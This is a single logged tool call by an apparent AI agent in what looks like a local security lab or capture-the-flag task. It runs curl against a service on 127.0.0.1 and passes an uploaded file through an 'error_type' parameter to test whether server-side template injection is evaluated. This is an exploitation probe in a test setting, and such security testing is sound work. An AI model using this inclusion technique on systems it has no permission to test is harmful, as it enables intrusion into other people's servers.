# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 error_type 动态包含上传的模板文件，验证 SSTI 是否求值","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 echo '--- static raw fetch ---' \u0026\u0026 curl -s -o /dev/null -w 'GET /static/images/poc.html -\u003e %{http_code}\\n' http://127.0.0.1:32931/static/images/poc.html \u0026\u0026 echo '--- include as template ---' \u0026\u0026 curl -s -i -b cj.txt --get --data-urlencode 'error_type=images/poc.html' --data-urlencode 'error_message=x' 'http://127.0.0.1:32931/error' | sed -n '1,45p'","timeout":40},"identifier":"ssti_include_uploaded"}
```

